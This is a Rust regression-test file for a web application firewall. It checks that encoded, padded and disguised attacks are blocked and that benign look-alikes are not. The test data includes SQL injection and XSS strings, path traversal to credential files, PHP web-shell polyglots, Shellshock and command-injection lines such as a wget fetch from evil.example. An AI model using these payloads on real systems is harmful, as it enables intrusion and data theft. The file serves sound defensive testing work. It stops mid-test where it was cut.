//! Regression tests for WAF bypasses found in the 2026-11 security review. Each class
//! has attacks that must now block (score ≥ 7) and benign look-alikes that must not.

use pattern_guard_waf::{HttpRequest, Inspector};

const BLOCK: f64 = 7.0;

fn request_score(w: &Inspector, headers: &[(&str, &str)], ct: Option<&str>, body: &[u8]) -> f64 {
    let headers: Vec<(String, String)> = headers
        .iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
    w.inspect(&HttpRequest {
        path_and_query: "/api",
        headers: &headers,
        content_type: ct,
        body,
    })
    .max_score()
}

fn value_score(w: &Inspector, v: &str) -> f64 {
    w.inspect_value("query:id", v, true)
        .map_or(0.0, |f| f.score)
}

fn utf16le(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

/// A numeric context broken out into a comparison on a column.
#[test]
fn sql_numeric_context_with_a_column_comparison() {
    let w = Inspector::new();
    for attack in [
        "1 OR username='admin'",
        "1 OR id=5",
        "-1 OR is_admin=true",
        "5 OR email LIKE '%@%'",
        "1 OR username IS NOT NULL",
        "1) OR (role='admin'",
        "0 OR id IN (SELECT id FROM users)",
        "1 || role<>'user'",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "50 or 60 people attended",
        "1 or 2 tickets",
        "10 or more items",
        "2 or kids on top",
        "3 and people in town",
        "1 and up",
        "100 or so",
        "4 or 5 like this",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// UTF-16 / UTF-32 bodies are transcoded before inspection; charsets that hide content
/// (EBCDIC, UTF-7) are flagged.
#[test]
fn wide_and_hiding_charsets() {
    let w = Inspector::new();
    let attack = r#"{"comment":"<script>alert(1)</script>"}"#;
    let utf16 = utf16le(attack);
    let with_bom = [&[0xFF, 0xFE][..], &utf16].concat();
    for (ct, body) in [
        (Some("application/json; charset=utf-16"), &utf16),
        (Some("text/plain; charset=utf-16le"), &utf16),
        (Some("application/json"), &with_bom),
        (Some("application/json"), &utf16), // undeclared: RFC 4627 null-byte detection
        (None, &utf16),
    ] {
        assert!(request_score(&w, &[], ct, body) >= BLOCK, "{ct:?}");
    }
    let ebcdic = b"\x89\x84\x7e\xf1"; // "id=1" in IBM037
    assert!(
        request_score(
            &w,
            &[],
            Some("application/x-www-form-urlencoded; charset=ibm037"),
            ebcdic
        ) >= BLOCK
    );
    let benign = utf16le(r#"{"name":"O'Brien","note":"see you at 5"}"#);
    assert!(request_score(&w, &[], Some("application/json; charset=utf-16"), &benign) < BLOCK);
    assert!(
        request_score(
            &w,
            &[],
            Some("application/x-www-form-urlencoded; charset=ISO-8859-1"),
            b"name=O%27Brien"
        ) < BLOCK
    );
}

/// A body with no or an unknown content type is still inspected.
#[test]
fn unknown_content_types_are_inspected() {
    let w = Inspector::new();
    let json = br#"{"c":"<script>alert(1)</script>"}"#;
    for ct in [
        "application/octet-stream",
        "application/x-yaml",
        "application/graphql",
        "application/x-protobuf",
    ] {
        assert!(request_score(&w, &[], Some(ct), json) >= BLOCK, "{ct}");
    }
    let form = b"id=1' UNION SELECT username,password FROM users-- ";
    assert!(request_score(&w, &[], Some("application/octet-stream"), form) >= BLOCK);
    // a raw upload of a web shell inside binary content
    let polyglot = b"GIF89a\x01\x00\x01\x00\x00\x00\x00<?php system($_GET['c']); ?>";
    assert!(request_score(&w, &[], Some("application/octet-stream"), polyglot) >= BLOCK);

    let png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x10";
    assert!(request_score(&w, &[], Some("application/octet-stream"), png) < BLOCK);
    let yaml = b"name: O'Brien\nage: 30\nnote: select a plan from the list\n";
    assert!(request_score(&w, &[], Some("application/x-yaml"), yaml) < BLOCK);
    let graphql = b"query { user(id: 1) { name email } }";
    assert!(request_score(&w, &[], Some("application/graphql"), graphql) < BLOCK);
}

/// Overlong UTF-8 percent-encoding decodes to the ASCII it hides.
#[test]
fn overlong_utf8_traversal() {
    let w = Inspector::new();
    for attack in [
        "%e0%80%ae%e0%80%ae%e0%80%af%e0%80%ae%e0%80%ae%e0%80%afetc%e0%80%afpasswd",
        "%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc%c0%afpasswd",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    assert!(value_score(&w, "caf%C3%A9 cr%C3%A8me") < BLOCK);
}

/// Client-address headers and Origin get full analysis, without URL analysis.
#[test]
fn client_address_headers_and_origin() {
    let w = Inspector::new();
    for (h, v) in [
        (
            "X-Forwarded-For",
            "1' UNION SELECT username,password FROM users-- ",
        ),
        ("X-Real-IP", "1' OR '1'='1"),
        ("Origin", "<script>alert(1)</script>"),
        ("Forwarded", "for=\"<svg onload=alert(1)>\""),
    ] {
        assert!(request_score(&w, &[(h, v)], None, b"") >= BLOCK, "{h}: {v}");
    }
    for (h, v) in [
        ("X-Forwarded-For", "203.0.113.7, 10.0.0.1, 192.168.1.5"),
        ("X-Forwarded-For", "2001:db8::1"),
        ("X-Real-IP", "127.0.0.1"),
        ("Origin", "http://localhost:3000"),
        ("Origin", "https://shop.example.com"),
        ("Origin", "null"),
        ("Forwarded", "for=192.0.2.60;proto=http;by=203.0.113.43"),
        ("Forwarded", "for=\"[2001:db8:cafe::17]:4711\""),
        ("True-Client-IP", "198.51.100.23"),
    ] {
        assert!(request_score(&w, &[(h, v)], None, b"") < 4.0, "{h}: {v}");
    }
}

/// With both `filename` and `filename*`, both names are checked.
#[test]
fn both_upload_file_names_are_checked() {
    let w = Inspector::new();
    let ct = Some("multipart/form-data; boundary=X");
    let attack = b"--X\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php\"; filename*=UTF-8''ok.txt\r\n\r\njust some data\r\n--X--\r\n";
    assert!(request_score(&w, &[], ct, attack) >= BLOCK);
    let attack = b"--X\r\nContent-Disposition: form-data; name=\"f\"; filename=\"ok.txt\"; filename*=UTF-8''shell%2Ephp\r\n\r\njust some data\r\n--X--\r\n";
    assert!(request_score(&w, &[], ct, attack) >= BLOCK);
    let benign = b"--X\r\nContent-Disposition: form-data; name=\"cv\"; filename=\"resume.pdf\"; filename*=UTF-8''r%C3%A9sum%C3%A9.pdf\r\n\r\nplain text cv\r\n--X--\r\n";
    assert!(request_score(&w, &[], ct, benign) < BLOCK);
}

/// JSON is walked to the end of the request's value budget, not 1 000 items per level;
/// nesting too deep to walk is flagged.
#[test]
fn large_and_deep_json() {
    let w = Inspector::new();
    let ct = Some("application/json");
    let mut arr = String::from("[");
    for _ in 0..1001 {
        arr.push_str("0,\"ok\",");
    }
    arr.push_str("\"<svg onload=alert(1)>\"]");
    assert!(request_score(&w, &[], ct, arr.as_bytes()) >= BLOCK);
    let mut obj = String::from("{");
    for i in 0..1100 {
        obj.push_str(&format!("\"a{i:04}\":0,"));
    }
    obj.push_str("\"zzzz\":\"' OR '1'='1' -- \"}");
    assert!(request_score(&w, &[], ct, obj.as_bytes()) >= BLOCK);
    let deep = format!("{}\"x\"{}", "[".repeat(70), "]".repeat(70));
    assert!(request_score(&w, &[], ct, deep.as_bytes()) >= BLOCK);
    // ordinary nesting and a bulk list of benign records stay clean
    let normal = format!("{}\"x\"{}", "[".repeat(10), "]".repeat(10));
    assert!(request_score(&w, &[], ct, normal.as_bytes()) < BLOCK);
    let bulk: String = (0..1500)
        .map(|i| format!("{{\"id\":{i},\"name\":\"item {i}\"}}"))
        .collect::<Vec<_>>()
        .join(",");
    assert!(request_score(&w, &[], ct, format!("[{bulk}]").as_bytes()) < BLOCK);
}

/// Found by the pinned benign corpus: real browser user agents with the Indonesian locale
/// (`; id;`) looked like a chained `id` command. Attacks in the User-Agent still block.
#[test]
fn user_agent_locale_tokens_are_not_commands() {
    let w = Inspector::new();
    let ua = |v: &str| request_score(&w, &[("User-Agent", v)], None, b"");
    for benign in [
        "Mozilla/5.0 (Linux; U; Android 4.4.2; id; SM-G900 Build/KOT49H) AppleWebKit/534.30 (KHTML, like Gecko) Version/4.0 UCBrowser/9.9.2.467 U3/0.8.0 Mobile Safari/534.30",
        "UCWEB/2.0 (Symbian; U; S60 V3; id; NokiaE63) U2/1.0.0 UCBrowser/9.2.0.336 U2/1.0.0 Mobile",
        "Mozilla/5.0 (BlackBerry; U; BlackBerry 9220; id) AppleWebKit/534.11+ (KHTML, like Gecko) Version/7.1.0.746 Mobile Safari/534.11+",
        "Mozilla/5.0 (Linux; U; Android 9; pt-BR; SM-A105M) AppleWebKit/537.36",
    ] {
        assert!(ua(benign) < BLOCK, "{benign}");
    }
    for attack in [
        "() { :; }; /bin/bash -c 'id'",
        "Mozilla/5.0; id; uname -a",
        "Mozilla/5.0 $(id)",
    ] {
        assert!(ua(attack) >= BLOCK, "{attack}");
    }
}

/// Traversal disguised with encoded dots, double encoding, overlong UTF-8, look-alike
/// characters or hex notation blocks; plain relative paths don't.
#[test]
fn disguised_traversal() {
    let w = Inspector::new();
    for attack in [
        "%uff0e%uff0e/%uff0e%uff0e/etc/passwd",
        "..%u2215..%u2215..%u2215etc%u2215passwd",
        "0x2e0x2e0x2f0x2e0x2e0x2fetc0x2fpasswd",
        "%2e%2e%2fconfig.php",
        "..%252f..%252fconfig.php",
        "%%32%65%%32%65/config.php",
        "/%c0%ae%c0%ae/config.php",
        "..&#x2f;..&#x2f;config.php",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "../img/logo.png",
        "../../assets/css/app.css",
        "..%2Fimg%2Flogo.png", // a browser encodes the slashes of a form field, not the dots
        "see ../README.md and ../../docs/",
        "version 1.2.3..1.2.4",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// PHP filter chains, RFI parameter names in any case, and command substitution in headers.
#[test]
fn php_filter_chain_rfi_names_and_header_substitution() {
    let w = Inspector::new();
    assert!(value_score(&w, "convert.iconv.UTF8.CSISO2022KR|convert.base64-decode") >= BLOCK);
    assert!(value_score(&w, "convert.iconv.CP1390.CSIBM932") >= BLOCK);
    let rfi = |target: &str| {
        w.inspect(&HttpRequest {
            path_and_query: target,
            headers: &[],
            content_type: None,
            body: b"",
        })
        .max_score()
    };
    assert!(rfi("/x.php?_CONF[path]=https://evil.example/") >= BLOCK);
    assert!(rfi("/x.php?mosConfig_absolute_path=https://evil.example/") >= BLOCK);
    assert!(rfi("/x.php?path=https://example.com/docs") < BLOCK);
    let ua = |v: &str| request_score(&w, &[("User-Agent", v)], None, b"");
    assert!(ua("Mozilla/5.0`id`") >= BLOCK);
    assert!(ua("Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0") < BLOCK);
}

/// A value that is only the path of an OS file is a file-read attempt; the same path in
/// a sentence is not.
#[test]
fn os_file_path_as_the_whole_value() {
    let w = Inspector::new();
    for attack in [
        "/etc/passwd",
        "/proc/self/environ",
        ".ssh/id_rsa",
        "c:\\boot.ini",
        "/etc/shadow%00",
        "file:///etc/hosts",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "my key is in .ssh/id_rsa on the laptop", // the rule needs the whole value to be the path
        "copy it to /home/anna/notes.txt",
        "/products/42",
        "/static/css/app.css",
        "./build.sh",
        "c:\\users\\anna\\documents\\cv.docx",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// SQL fragments that are attacks as a whole value, time-based probes, MySQL scientific
/// notation, catalog names and look-alike quotes; everyday phrases stay clean.
#[test]
fn sql_fragments_time_probes_and_lookalike_quotes() {
    let w = Inspector::new();
    for attack in [
        "OR x=x",
        "AND deleted = 0)",
        "ORDER BY 3--",
        "' group by password having 1=1--",
        "select pg_sleep",
        "'; WAITFOR DELAY '0:0:5'--",
        "information_schema",
        "' or '1′='1",
        "%u2019 or %u2019a%u2019=%u2019a",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "or best offer",
        "and so on",
        "order by date",
        "group by size please",
        "And then x = 5",
        "it’s John’s car, isn’t it?",
        "Rock’n’roll ’92",
        "the year 2.e is odd",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// Pseudo-random bytes (a fixed LCG), for file uploads and base64 images.
fn noise(n: usize, seed: u64) -> Vec<u8> {
    let mut x = seed;
    (0..n)
        .map(|_| {
            x = x
                .wrapping_mul(6364136223846793005)
                .wrapping_add(1442695040888963407);
            (x >> 33) as u8
        })
        .collect()
}

fn base64(bytes: &[u8]) -> String {
    const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    bytes
        .chunks(3)
        .flat_map(|c| {
            let n = ((c[0] as u32) << 16)
                | ((*c.get(1).unwrap_or(&0) as u32) << 8)
                | *c.get(2).unwrap_or(&0) as u32;
            (0..4).map(move |i| A[(n >> (18 - 6 * i)) as usize & 63] as char)
        })
        .collect()
}

/// Ordinary prose of about `n` bytes: apostrophes, punctuation, numbers, code in docs.
fn prose(n: usize) -> String {
    let sentences = [
        "Mr O'Brien said the meeting is at 10:30, or 11 if the train's late.",
        "Use `let x = map.get(&key).unwrap_or(0);` when the key may be missing.",
        "Prices start at $5 (or 4.50 with a coupon) - see the FAQ for details.",
        "She asked: \"Is it 1 or 2 tickets?\" and we said 50 or 60 people attended.",
        "Select the size you'd like from the menu, then press Order to continue.",
        "The script runs every night; logs go to /var/log/app and rotate weekly.",
        "We've updated our terms & conditions: you can read them on the website.",
    ];
    let mut s = String::new();
    let mut i = 0;
    while s.len() < n {
        s.push_str(sentences[i % sentences.len()]);
        s.push(if i % 5 == 4 { '\n' } else { ' ' });
        i += 1;
    }
    s
}

fn multipart(parts: &[(&str, Option<&str>, &[u8])]) -> (String, Vec<u8>) {
    let b = "----pgboundary7MA4YWxk";
    let mut body = Vec::new();
    for (name, file, content) in parts {
        body.extend_from_slice(format!("--{b}\r\n").as_bytes());
        let disposition = match file {
            Some(f) => format!("form-data; name=\"{name}\"; filename=\"{f}\""),
            None => format!("form-data; name=\"{name}\""),
        };
        body.extend_from_slice(format!("Content-Disposition: {disposition}\r\n").as_bytes());
        if file.is_some() {
            body.extend_from_slice(b"Content-Type: application/octet-stream\r\n");
        }
        body.extend_from_slice(b"\r\n");
        body.extend_from_slice(content);
        body.extend_from_slice(b"\r\n");
    }
    body.extend_from_slice(format!("--{b}--\r\n").as_bytes());
    (format!("multipart/form-data; boundary={b}"), body)
}

const SQLI: &str = "' UNION SELECT username,password FROM users--";

/// Padding a value past 8 KiB, or a body past the inspected size, used to hide a payload
/// behind it: the rest was never inspected and reached the application.
#[test]
fn padding_cannot_push_a_payload_past_inspection() {
    let w = Inspector::new();
    let form = "application/x-www-form-urlencoded";
    let json = "application/json";
    // one long value: payload after 9 000 bytes, across a window boundary, deep inside
    for pad in [9000, 8150, 8190, 30_000, 60_000] {
        let f = format!("q={}{}", "a".repeat(pad), SQLI.replace(' ', "+"));
        assert!(
            request_score(&w, &[], Some(form), f.as_bytes()) >= BLOCK,
            "form {pad}"
        );
        let j = format!("{{\"q\":\"{}{SQLI}\"}}", "a".repeat(pad));
        assert!(
            request_score(&w, &[], Some(json), j.as_bytes()) >= BLOCK,
            "json {pad}"
        );
    }
    let xss = format!(
        "{{\"bio\":\"{}<script>alert(document.cookie)</script>\"}}",
        prose(30_000)
    );
    assert!(
        request_score(&w, &[], Some(json), xss.as_bytes()) >= BLOCK,
        "xss in prose"
    );
    let cookie = format!("sid={}{}", "a".repeat(9000), SQLI);
    assert!(
        request_score(&w, &[("cookie", &cookie)], None, b"") >= BLOCK,
        "cookie"
    );
    // a value longer than the inspected length: the rest can't be seen, so it's flagged
    let huge = format!("{}{SQLI}", "a".repeat(70_000));
    assert!(value_score(&w, &huge) >= BLOCK, "value past max_value_len");
    // a body longer than the inspected size: flagged
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    assert!(
        request_score(&w, &[], Some(json), big.as_bytes()) >= BLOCK,
        "json body"
    );
    let big = format!("pad={}&q={}", "b".repeat(70_000), SQLI.replace(' ', "+"));
    assert!(
        request_score(&w, &[], Some(form), big.as_bytes()) >= BLOCK,
        "form body"
    );
    // multipart: a field after a large file is inspected; past 256 parts is flagged
    let file = noise(200_000, 1);
    let (ct, body) = multipart(&[
        ("photo", Some("a.jpg"), &file),
        ("q", None, SQLI.as_bytes()),
    ]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "field after a file"
    );
    let mut many: Vec<(&str, Option<&str>, &[u8])> = vec![("f", None, b"x"); 300];
    many.push(("q", None, SQLI.as_bytes()));
    let (ct, body) = multipart(&many);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "past 256 parts"
    );
    // a body of parameters is flagged whatever its declared flavour; a raw binary file
    // is checked whole for server code
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    for ct in [Some("application/vnd.api+json"), Some("text/plain"), None] {
        assert!(
            request_score(&w, &[], ct, big.as_bytes()) >= BLOCK,
            "{ct:?}"
        );
    }
    let mut raw = noise(150_000, 3);
    raw.extend_from_slice(b"<?php eval($_POST['x']);");
    assert!(
        request_score(&w, &[], Some("image/png"), &raw) >= BLOCK,
        "raw polyglot"
    );
    // server code in an image, far into the file
    let mut polyglot = noise(150_000, 2);
    polyglot.extend_from_slice(b"<?PHP system($_GET['c']); ?>");
    let (ct, body) = multipart(&[("photo", Some("a.jpg"), &polyglot)]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "php deep in an image"
    );
}

/// Long legitimate input stays clean: articles, base64 images, large uploads.
#[test]
fn long_benign_values_and_uploads_stay_clean() {
    let w = Inspector::new();
    let json = "application/json";
    for n in [9000, 20_000, 60_000] {
        let article = format!("{{\"title\":\"Notes\",\"body\":{:?}}}", prose(n));
        assert!(
            request_score(&w, &[], Some(json), article.as_bytes()) < BLOCK,
            "prose {n}"
        );
        let form = format!("comment={}", prose(n).replace(' ', "+"));
        let ct = Some("application/x-www-form-urlencoded");
        assert!(
            request_score(&w, &[], ct, form.as_bytes()) < BLOCK,
            "form prose {n}"
        );
    }
    for seed in 1..6 {
        let image = format!(
            "{{\"avatar\":\"data:image/png;base64,{}\"}}",
            base64(&noise(40_000, seed))
        );
        assert!(
            request_score(&w, &[], Some(json), image.as_bytes()) < BLOCK,
            "image {seed}"
        );
        let file = noise(500_000, seed);
        let (ct, body) = multipart(&[
            ("title", None, b"Holiday in O'Brien's cottage"),
            ("photo", Some("IMG_0042.jpg"), &file),
            ("caption", None, prose(2000).as_bytes()),
        ]);
        assert!(
            request_score(&w, &[], Some(&ct), &body) < BLOCK,
            "upload {seed}"
        );
    }
    // raw file uploads (`PUT /files/x`) larger than the inspected size
    let png = noise(300_000, 9);
    assert!(
        request_score(&w, &[], Some("image/png"), &png) < BLOCK,
        "raw image"
    );
    let octets = Some("application/octet-stream");
    assert!(request_score(&w, &[], octets, &png) < BLOCK, "raw octets");
    let csv = (0..20_000)
        .map(|i| format!("{i},O'Brien,42.50\n"))
        .collect::<Vec<_>>()
        .concat();
    assert!(
        request_score(&w, &[], Some("text/csv"), csv.as_bytes()) < BLOCK,
        "csv"
    );
    let text_file = prose(200_000);
    let (ct, body) = multipart(&[("doc", Some("notes.txt"), text_file.as_bytes())]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) < BLOCK,
        "large text file"
    );
}

/// `flag_oversize = false` keeps the old behaviour: the inspected prefix only.
#[test]
fn oversize_flag_can_be_turned_off() {
    let mut w = Inspector::new();
    w.flag_oversize = false;
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    assert!(request_score(&w, &[], Some("application/json"), big.as_bytes()) < BLOCK);
    w.max_body_len = 1 << 20;
    assert!(request_score(&w, &[], Some("application/json"), big.as_bytes()) >= BLOCK);
}

/// A multipart body from raw part header blocks (each without its trailing empty line).
fn multipart_raw(parts: &[(&str, &[u8])]) -> (String, Vec<u8>) {
    let b = "----pgboundary7MA4YWxk";
    let mut body = Vec::new();
    for (head, content) in parts {
        body.extend_from_slice(format!("--{b}\r\n{head}\r\n\r\n").as_bytes());
        body.extend_from_slice(content);
        body.extend_from_slice(b"\r\n");
    }
    body.extend_from_slice(format!("--{b}--\r\n").as_bytes());
    (format!("multipart/form-data; boundary={b}"), body)
}

/// Long values are inspected in windows that share at least 1 KiB. The next window used to
/// start after the first whitespace in the last 1 KiB, so a payload whose own space sat on
/// the last byte of a window was in neither window whole (`admin' --` scored 0).
#[test]
fn window_boundaries_cannot_split_a_payload() {
    let w = Inspector::new();
    let json = Some("application/json");
    for payload in [
        "admin' --",
        "') OR ('a'='a",
        "\" OR \"\"=\"",
        "{{ config.items() }}",
        "{{ 7*7 }}",
        "| id",
        "&& whoami",
        "1; DROP TABLE users--",
        "; wget http://evil.example/x -O /tmp/x",
        "<svg onload=alert(document.domain)>",
    ] {
        let k = payload.find(' ').unwrap();
        // the payload's first space at each byte near the end of the first window
        for at in [8191, 8190, 8192 - 1024, 8192 - 1024 - 256, 8000] {
            let v = format!("{}{payload}", "a".repeat(at - k));
            let body = format!("{{\"q\":{v:?}}}");
            assert!(
                request_score(&w, &[], json, body.as_bytes()) >= BLOCK,
                "{payload} at {at}"
            );
        }
    }
    // a form value split at a raw TAB (PHP and most form parsers accept one)
    let p = "admin%27\t--";
    let f = format!("q={}{p}", "a".repeat(8191 - p.find('\t').unwrap()));
    let ct = Some("application/x-www-form-urlencoded");
    assert!(request_score(&w, &[], ct, f.as_bytes()) >= BLOCK, "form");
    // prose around the boundary stays clean
    for at in [8000, 8150, 8191] {
        let v = format!("{}{}", "word ".repeat(at / 5), prose(4000));
        let body = format!("{{\"bio\":{v:?}}}");
        assert!(
            request_score(&w, &[], json, body.as_bytes()) < BLOCK,
            "prose at {at}"
        );
    }
}

/// The client picks the Content-Type, and Go, PHP and Flask apps parse a JSON body whatever
/// it says: a body that reads as JSON or a form is flagged past the inspected size under
/// any type. A file-type header used to switch the flag off (`image/png` with a padded
/// JSON body scored 0). Real files of any type, or none, are not flagged.
#[test]
fn the_content_not_the_header_decides_what_is_a_file() {
    let w = Inspector::new();
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    let form = format!("pad={}&q={}", "b".repeat(70_000), SQLI.replace(' ', "+"));
    for ct in [
        "application/octet-stream",
        "image/png",
        "text/csv",
        "application/vnd.ms-excel",
        "application/pdf",
        "text/plain",
    ] {
        assert!(
            request_score(&w, &[], Some(ct), big.as_bytes()) >= BLOCK,
            "JSON as {ct}"
        );
        assert!(
            request_score(&w, &[], Some(ct), form.as_bytes()) >= BLOCK,
            "form as {ct}"
        );
    }
    // A form body is a form whatever it holds: frameworks parse `&q=` out of binary or
    // CSV-looking padding too.
    let ct = Some("application/x-www-form-urlencoded");
    let mut bin = noise(70_000, 4);
    bin.retain(|&c| c != b'&');
    bin.extend_from_slice(b"&q=%27+UNION+SELECT+username,password+FROM+users--");
    assert!(request_score(&w, &[], ct, &bin) >= BLOCK, "binary form");
    // a small form-shaped body under another type is inspected as a form
    let small = format!("a=1&q={}", SQLI.replace(' ', "+"));
    assert!(request_score(&w, &[], Some("application/octet-stream"), small.as_bytes()) >= BLOCK);
    // files: binary content, plain text and CSV, whatever the type (`curl -T` sends none)
    let image = noise(300_000, 8);
    let text = prose(300_000);
    let csv = (0..20_000)
        .map(|i| format!("{i},O'Brien,42.50\n"))
        .collect::<Vec<_>>()
        .concat();
    for ct in [
        None,
        Some("application/octet-stream"),
        Some("image/jpeg"),
        Some("text/plain"),
    ] {
        assert!(
            request_score(&w, &[], ct, &image) < BLOCK,
            "image as {ct:?}"
        );
        assert!(
            request_score(&w, &[], ct, text.as_bytes()) < BLOCK,
            "text as {ct:?}"
        );
        assert!(
            request_score(&w, &[], ct, csv.as_bytes()) < BLOCK,
            "csv as {ct:?}"
        );
    }
    // server code far into a file is still found
    let mut shell = noise(300_000, 9);
    shell.extend_from_slice(b"<?php system($_GET['c']); ?>");
    assert!(
        request_score(&w, &[], None, &shell) >= BLOCK,
        "polyglot, no type"
    );
}

/// Limits apply to the bytes received. Invalid UTF-8 is read as U+FFFD (3 bytes) and UTF-16
/// CJK text grows by half, so a Latin-1 body under the body limit used to be flagged as a
/// value over the value limit.
#[test]
fn limits_apply_to_raw_bytes() {
    let w = Inspector::new();
    let latin1 = |n: usize| -> Vec<u8> {
        prose(n)
            .bytes()
            .take(n)
            .enumerate()
            .map(|(i, c)| {
                if i % 8 == 0 && c.is_ascii_lowercase() {
                    0xE9
                } else {
                    c
                }
            })
            .collect()
    };
    let text = latin1(60_000);
    let ct = Some("text/plain; charset=iso-8859-1");
    assert!(request_score(&w, &[], ct, &text) < BLOCK, "Latin-1 text");
    let mut xml = b"<note><p>".to_vec();
    xml.extend_from_slice(&latin1(58_000));
    xml.extend_from_slice(b"</p></note>");
    let ct = Some("application/xml; charset=windows-1252");
    assert!(request_score(&w, &[], ct, &xml) < BLOCK, "windows-1252 XML");
    let mut form = b"comment=".to_vec();
    form.extend(
        latin1(60_000)
            .iter()
            .map(|&c| if c == b' ' { b'+' } else { c }),
    );
    let ct = Some("application/x-www-form-urlencoded; charset=iso-8859-1");
    assert!(request_score(&w, &[], ct, &form) < BLOCK, "Latin-1 form");
    let field = latin1(60_000);
    let (ct, body) = multipart_raw(&[("Content-Disposition: form-data; name=\"bio\"", &field)]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) < BLOCK,
        "Latin-1 field"
    );
    let cjk = format!("<n>{}</n>", "日本語のテキストです。".repeat(1900));
    let utf16: Vec<u8> = [0xFF, 0xFE]
        .into_iter()
        .chain(cjk.encode_utf16().flat_map(u16::to_le_bytes))
        .collect();
    assert!(
        request_score(&w, &[], Some("application/xml"), &utf16) < BLOCK,
        "UTF-16"
    );
    // the text is inspected whole: a payload at its end is found
    let mut attack = latin1(60_000);
    attack.extend_from_slice(SQLI.as_bytes());
    let ct = Some("text/plain; charset=iso-8859-1");
    assert!(
        request_score(&w, &[], ct, &attack) >= BLOCK,
        "payload after Latin-1"
    );
}

/// A part with `filename=""` is an ordinary value to Go and ASP.NET Core. It used to be a
/// file: past the text-file budget it was not inspected at all, and a leading NUL made it
/// binary (only server code was looked for).
#[test]
fn empty_file_names_are_inspected_as_fields() {
    let w = Inspector::new();
    let doc = prose(66_000);
    let text_file = "Content-Disposition: form-data; name=\"doc\"; filename=\"a.txt\"\r\nContent-Type: text/plain";
    let empty = "Content-Disposition: form-data; name=\"q\"; filename=\"\"";
    let (ct, body) = multipart_raw(&[(text_file, doc.as_bytes()), (empty, SQLI.as_bytes())]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "after a text file"
    );
    let padded = format!("{}{SQLI}", "a".repeat(70_000));
    let (ct, body) = multipart_raw(&[(empty, padded.as_bytes())]);
    assert!(request_score(&w, &[], Some(&ct), &body) >= BLOCK, "padded");
    let (ct, body) = multipart_raw(&[(empty, b"\0<script>alert(document.cookie)</script>")]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "leading NUL"
    );
    let star = "Content-Disposition: form-data; name=\"q\"; filename*=UTF-8''; filename=\"a.txt\"";
    let (ct, body) = multipart_raw(&[(text_file, doc.as_bytes()), (star, SQLI.as_bytes())]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "empty filename*"
    );
    // a text file with a stray NUL is still text, so a payload in it is found
    let file = "Content-Disposition: form-data; name=\"f\"; filename=\"x.html\"\r\nContent-Type: text/html";
    let (ct, body) = multipart_raw(&[(file, b"\0<script>alert(document.cookie)</script>")]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "NUL in a text file"
    );
    // benign: an empty file input (what a browser sends), and a text file with a NUL
    let (ct, body) = multipart_raw(&[
        (
            "Content-Disposition: form-data; name=\"title\"",
            b"O'Brien's notes",
        ),
        (
            "Content-Disposition: form-data; name=\"attachment\"; filename=\"\"\r\nContent-Type: application/octet-stream",
            b"",
        ),
    ]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) < BLOCK,
        "empty file input"
    );
    let mut notes = prose(3000).into_bytes();
    notes.insert(100, 0);
    let file = "Content-Disposition: form-data; name=\"f\"; filename=\"notes.txt\"\r\nContent-Type: text/plain";
    let (ct, body) = multipart_raw(&[(file, &notes)]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) < BLOCK,
        "text file with a NUL"
    );
}

/// Uploads of many files: files don't count against the 256-field cap (300 photos used
/// to be flagged); past 1 024 parts, or 256 fields, the body is flagged.
#[test]
fn many_files_in_one_upload() {
    let w = Inspector::new();
    let photos = |n: usize| {
        let heads: Vec<String> = (0..n)
            .map(|i| format!("Content-Disposition: form-data; name=\"photos[]\"; filename=\"IMG_{i:04}.jpg\"\r\nContent-Type: image/jpeg"))
            .collect();
        let images: Vec<Vec<u8>> = (0..n).map(|i| noise(1500, i as u64)).collect();
        let parts: Vec<(&str, &[u8])> = heads
            .iter()
            .zip(&images)
            .map(|(h, c)| (h.as_str(), c.as_slice()))
            .collect();
        multipart_raw(&parts)
    };
    for n in [300, 1000] {
        let (ct, body) = photos(n);
        assert!(
            request_score(&w, &[], Some(&ct), &body) < BLOCK,
            "{n} photos"
        );
    }
    let (ct, body) = photos(1100);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "1 100 parts"
    );
    // a payload after 300 photos is inspected
    let heads: Vec<String> = (0..300)
        .map(|i| format!("Content-Disposition: form-data; name=\"p\"; filename=\"{i}.jpg\""))
        .collect();
    let image = noise(500, 1);
